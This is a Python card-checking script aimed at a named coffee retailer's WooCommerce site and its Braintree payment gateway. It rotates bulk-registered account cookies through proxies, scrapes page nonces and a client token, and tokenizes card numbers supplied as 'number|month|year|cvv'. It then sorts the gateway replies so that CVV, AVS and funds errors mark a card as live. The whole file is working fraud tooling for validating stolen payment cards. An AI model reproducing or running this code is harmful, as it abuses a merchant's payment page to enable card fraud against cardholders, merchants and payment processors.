import requests, re, base64, pickle, os, sys, time, json, random, uuid, logging
from gates.luma import (
    get_available_proxy, release_proxy, get_proxy_display_name,
    create_session_with_proxy, format_proxy_for_requests,
)

SESSIONS_FILE = "fe2.pkl"
SITE = "https://strawhousecoffee.com"
UA = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36"


# ── fallback billing if pkl has no address (shouldn't happen with new registers) ──
FALLBACK_BILLING = {
    "billing_first_name": "John",
    "billing_last_name": "Smith",
    "billing_company": "",
    "billing_country": "US",
    "billing_address_1": "476 West White Mountain Blvd",
    "billing_address_2": "",
    "billing_city": "Pinetop",
    "billing_state": "AZ",
    "billing_postcode": "85929",
    "billing_phone": "+12025551234",
}


class CardChecker:
    def __init__(self, sessions_data):
        # only accounts that have BOTH cookies AND a billing address on file
        self.accounts = [
            (email, info) for email, info in sessions_data.items()
            if (info.get("cookies")
                and info.get("first_name")
                and (info.get("address") or {}).get("street")
                and (info.get("address") or {}).get("zip"))
        ]
        self.total = len(self.accounts)
        self.idx = 0
        if self.total == 0:
            raise ValueError("No valid accounts (missing billing) in fe2.pkl — "
                             "re-register with the updated register_bulk.py")

    def _account_at(self, i):
        return self.accounts[i % self.total] if self.total else (None, {})

    def next_account(self, proxy_str=None):
        email, info = self._account_at(self.idx)
        self.idx = (self.idx + 1) % self.total if self.total else 0

        session = create_session_with_proxy(proxy_str)
        session.headers.update({"User-Agent": UA})
        for k, v in (info.get("cookies") or {}).items():
            session.cookies.set(k, v, domain=".strawhousecoffee.com")
        return session

    def billing_for_last(self):
        """Billing dict for the account we just handed out."""
        email, info = self._account_at(self.idx - 1)
        addr = info.get("address") or {}
        return {
            "billing_first_name": info.get("first_name") or FALLBACK_BILLING["billing_first_name"],
            "billing_last_name":  info.get("last_name")  or FALLBACK_BILLING["billing_last_name"],
            "billing_company": "",
            "billing_country": "US",
            "billing_address_1": addr.get("street") or FALLBACK_BILLING["billing_address_1"],
            "billing_address_2": "",
            "billing_city":      addr.get("city")   or FALLBACK_BILLING["billing_city"],
            "billing_state":     addr.get("state")  or FALLBACK_BILLING["billing_state"],
            "billing_postcode":  addr.get("zip")    or FALLBACK_BILLING["billing_postcode"],
            "billing_phone":     info.get("phone")  or FALLBACK_BILLING["billing_phone"],
            "billing_email":     email or "john.smith@example.com",
        }

    def _get_nonces(self, s):
        try:
            r = s.get(f"{SITE}/my-account/add-payment-method/", timeout=20)
            if "login" in r.url.lower():
                return None, None
            html = r.text

            cn = re.search(
                r'"type"\s*:\s*"credit_card"[^}]*?"client_token_nonce"\s*:\s*"([^"]+)"',
                html,
            )
            if not cn:
                cn = re.search(r'"client_token_nonce"\s*:\s*"([^"]+)"', html)
            if not cn:
                cn = re.search(
                    r'client_token_nonce["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                    html, re.IGNORECASE,
                )

            an = re.search(
                r'name="woocommerce-add-payment-method-nonce"\s+[^>]*?value="([^"]+)"',
                html,
            )
            if not an:
                an = re.search(
                    r'value="([^"]+)"\s+[^>]*?name="woocommerce-add-payment-method-nonce"',
                    html,
                )
            if not an:
                an = re.search(
                    r'woocommerce-add-payment-method-nonce["\']?\s*[:=]\s*["\']([^"\']+)["\']',
                    html, re.IGNORECASE,
                )

            return (cn.group(1) if cn else None), (an.group(1) if an else None)
        except Exception as e:
            logging.error(f"[brain] _get_nonces: {e}")
            return None, None

    def _get_bearer(self, s, nonce):
        try:
            r = s.post(
                f"{SITE}/wp-admin/admin-ajax.php",
                headers={
                    "accept": "*/*",
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "origin": SITE,
                    "referer": f"{SITE}/my-account/add-payment-method/",
                    "x-requested-with": "XMLHttpRequest",
                },
                data={"action": "wc_braintree_credit_card_get_client_token", "nonce": nonce},
                timeout=15,
            )
            if r.status_code != 200:
                return None
            encoded = r.json().get("data", "")
            decoded = base64.b64decode(encoded).decode("utf-8")
            auth = re.search(r'"authorizationFingerprint":"([^"]+)"', decoded)
            return auth.group(1) if auth else None
        except Exception:
            return None

    def _tokenize(self, card, bearer, billing=None, proxy_str=None, force_direct=False):
        parts = card.strip().split("|")
        if len(parts) != 4:
            return None
        num, mm, yy, cvv = parts

        if len(yy) == 4:
            yy = yy[2:]

        current_proxy = None if force_direct else proxy_str
        max_attempts = 1 if force_direct else 3

        for attempt in range(max_attempts):
            try:
                proxies = format_proxy_for_requests(current_proxy) if current_proxy else None

                headers = {
                    "Authorization": f"Bearer {bearer}",
                    "Braintree-Version": "2018-05-10",
                    "Content-Type": "application/json",
                    "Origin": "https://assets.braintreegateway.com",
                    "User-Agent": UA,
                }

                payload = {
                    "clientSdkMetadata": {
                        "source": "client",
                        "integration": "custom",
                        "sessionId": str(uuid.uuid4()),
                    },
                    "query": (
                        "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {"
                        " tokenizeCreditCard(input: $input) { token } }"
                    ),
                    "variables": {
                        "input": {
                            "creditCard": {
                                "number": num,
                                "expirationMonth": mm,
                                "expirationYear": yy,
                                "cvv": cvv,
                                **(
                                    {"billingAddress": {
                                        "firstName": billing.get("billing_first_name", "") or "",
                                        "lastName":  billing.get("billing_last_name",  "") or "",
                                        "streetAddress": billing.get("billing_address_1", "") or "",
                                        "locality":     billing.get("billing_city",    "") or "",
                                        "region":       billing.get("billing_state",   "") or "",
                                        "postalCode":   billing.get("billing_postcode","") or "",
                                        "countryCodeAlpha2": billing.get("billing_country", "US") or "US",
                                    }} if billing else {}
                                ),
                            },
                            "options": {"validate": False},
                        }
                    },
                    "operationName": "TokenizeCreditCard",
                }

                with requests.Session() as session:
                    session.proxies = proxies or {}
                    session.verify = False
                    r = session.post(
                        "https://payments.braintree-api.com/graphql",
                        headers=headers,
                        json=payload,
                        timeout=25,
                    )

                if r.status_code == 200:
                    resp = r.json()
                    if "errors" not in resp:
                        return resp["data"]["tokenizeCreditCard"]["token"]
                    print(f"[brain] GraphQL errors: {resp['errors']}")
                    return None

                print(f"[brain] GraphQL HTTP {r.status_code}")
            except Exception as e:
                print(f"[brain] Tokenize attempt {attempt+1}: {e}")
                if force_direct:
                    break
                if "proxy" in str(e).lower() or "connection" in str(e).lower():
                    if current_proxy:
                        release_proxy(current_proxy)
                    current_proxy = get_available_proxy(ip_only=True)
                    time.sleep(1)
                    continue
            break

        return None

    def _get_full_message(self, html):
        m = re.search(r'<div[^>]*class="[^"]*woocommerce-message[^"]*"[^>]*>(.*?)</div>', html, re.DOTALL)
        if m:
            return re.sub(r'<[^>]+>', '', m.group(1)).strip()

        m = re.search(r'<ul class="woocommerce-error"[^>]*>(.*?)</ul>', html, re.DOTALL)
        if m:
            li = re.search(r'<li[^>]*>(.*?)</li>', m.group(1), re.DOTALL)
            if li:
                return re.sub(r'<[^>]+>', '', li.group(1)).strip()

        m = re.search(r'<div[^>]*class="[^"]*woocommerce[^"]*"[^>]*>(.*?)</div>', html, re.DOTALL)
        if m:
            return re.sub(r'<[^>]+>', '', m.group(1)).strip()[:200]

        try:
            res = html.split("Status code")[1].split("</li>")[0].strip()
            return res
        except Exception:
            pass

        return ""

    def _classify(self, msg):
        m = msg.lower()

        if "successfully added" in m or "payment method added" in m:
            return "approved", "APPROVED"
        if "duplicate" in m:
            return "approved", "APPROVED"
        if "security code" in m or "cvv" in m:
            return "approved", "CVV"
        if "avs" in m or "postal code" in m or "invalid_billing_address" in m:
            return "approved", "AVS"
        if "insufficient" in m or "funds" in m:
            return "approved", "FUNDS"
        if "expired" in m:
            return "approved", "EXPIRED"

        if "81801" in m or "must have at least one field" in m:
            return "declined", "ERR-BT-ADDR"
        if "status code" in m:
            return "declined", "ERR-BT"

        if any(w in m for w in ["declined", "denied", "do not honor", "not permitted"]):
            return "declined", "DECLINED"
        if any(w in m for w in ["incorrect", "invalid"]):
            return "declined", "INVALID"

        return "declined", "UNKNOWN"


def _norm_sessions(data):
    """Return {email: {cookies, first_name, last_name, address, phone}} from any known shape."""
    out = {}

    # {"accounts": [ {...}, ... ]}  ← register_bulk.py / strawhouse_sessions.pkl
    if isinstance(data, dict) and "accounts" in data and isinstance(data["accounts"], list):
        for acc in data["accounts"]:
            if not isinstance(acc, dict):
                continue
            email = acc.get("email") or acc.get("username")
            cookies = acc.get("cookies") or {}
            if not email or not cookies:
                continue
            out[email] = {
                "cookies": cookies,
                "first_name": acc.get("first_name", ""),
                "last_name":  acc.get("last_name", ""),
                "address":    acc.get("address") or {},
                "phone":      acc.get("phone", ""),
            }
        return out

    # plain {email: cookies}  ← legacy
    if isinstance(data, dict):
        for email, cookies in data.items():
            if isinstance(cookies, dict):
                out[email] = {
                    "cookies": cookies,
                    "first_name": "", "last_name": "",
                    "address": {}, "phone": "",
                }
        return out

    # list of account dicts
    if isinstance(data, list):
        for acc in data:
            if not isinstance(acc, dict):
                continue
            email = acc.get("email") or acc.get("username")
            cookies = acc.get("cookies") or {}
            if not email or not cookies:
                continue
            out[email] = {
                "cookies": cookies,
                "first_name": acc.get("first_name", ""),
                "last_name":  acc.get("last_name", ""),
                "address":    acc.get("address") or {},
                "phone":      acc.get("phone", ""),
            }
        return out

    return out


def load_sessions():
    if not os.path.exists(SESSIONS_FILE):
        return None
    with open(SESSIONS_FILE, "rb") as f:
        raw = pickle.load(f)
    return _norm_sessions(raw)


_checker_instance = None


def mejorbrain(ccx, proxy_str=None):
    """
    Braintree Auth AVS (strawhousecoffee.com).
    Cookies from fe2.pkl — supports {"accounts": [...]} and {email: cookies}.
    Billing pulled per-account from the pkl (accurate name/address/email).
    proxy_str="" → Direct إجباري
    proxy_str=None → Auto
    """
    global _checker_instance

    using_default_proxy = False
    force_direct = False

    if proxy_str == "":
        proxy_str = None
        force_direct = True
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default_proxy = True
    proxy_display = get_proxy_display_name(proxy_str) if proxy_str else "Direct"

    try:
        if _checker_instance is None:
            sessions = load_sessions()
            if not sessions:
                return {"status": "declined", "message": f"{SESSIONS_FILE} not found or empty",
                        "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}
            _checker_instance = CardChecker(sessions)

        ccx = ccx.strip()

        # Try up to 5 different accounts — fe2.pkl contains many, some may
        # have expired cookies. First one that yields both nonces wins.
        s = None
        cn = an = None
        last_err = None
        for _try in range(5):
            s = _checker_instance.next_account(proxy_str)
            cn, an = _checker_instance._get_nonces(s)
            if cn and an:
                break
            last_err = f"account {_checker_instance.idx - 1} dead"
            logging.warning(f"[brain] nonces failed (try {_try+1}/5): {last_err}")

        if not cn or not an:
            return {"status": "declined",
                    "message": f"Failed to get nonces (all accounts dead: {last_err})",
                    "result_type": "DECLINED", "card_info": {},
                    "proxy_ip": proxy_display}

        bearer = _checker_instance._get_bearer(s, cn)
        if not bearer:
            return {"status": "declined", "message": "Failed to get bearer token",
                    "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
        billing = _checker_instance.billing_for_last()
        print(f"[brain] billing → email={billing.get('billing_email')!r} "
              f"street={billing.get('billing_address_1')!r} "
              f"zip={billing.get('billing_postcode')!r} "
              f"city={billing.get('billing_city')!r} "
              f"state={billing.get('billing_state')!r}")

        token = _checker_instance._tokenize(ccx, bearer, billing, proxy_str, force_direct=force_direct)
        if not token:
            return {"status": "declined", "message": "Failed to tokenize card",
                    "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}

        # billing already fetched above (used for tokenization too)
        data = {
            "payment_method": "braintree_credit_card",
            "wc_braintree_credit_card_payment_nonce": token,
            "wc_braintree_device_data": "",
            "wc-braintree-credit-card-tokenize-payment-method": "true",
            "woocommerce-add-payment-method-nonce": an,
            "_wp_http_referer": "/my-account/add-payment-method/",
            "woocommerce_add_payment_method": "1",
        }
        data.update(billing)

        try:
            r = s.post(
                f"{SITE}/my-account/add-payment-method/",
                headers={
                    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": SITE,
                    "referer": f"{SITE}/my-account/add-payment-method/",
                    "user-agent": UA,
                },
                data=data,
                timeout=20,
                allow_redirects=True,
            )

            full_msg = _checker_instance._get_full_message(r.text)
            if not full_msg:
                r2 = s.get(f"{SITE}/my-account/payment-methods/", timeout=10)
                full_msg = _checker_instance._get_full_message(r2.text)
            if not full_msg:
                full_msg = "No response from gateway"

            status, result_type = _checker_instance._classify(full_msg)

            return {
                "status": status,
                "message": full_msg[:200],
                "result_type": result_type,
                "card_info": {},
                "proxy_ip": proxy_display,
            }
        except Exception as e:
            return {"status": "declined", "message": f"Error: {str(e)[:100]}",
                    "result_type": "DECLINED", "card_info": {}, "proxy_ip": proxy_display}
    finally:
        if using_default_proxy and proxy_str:
            try:
                release_proxy(proxy_str)
            except Exception:
                pass
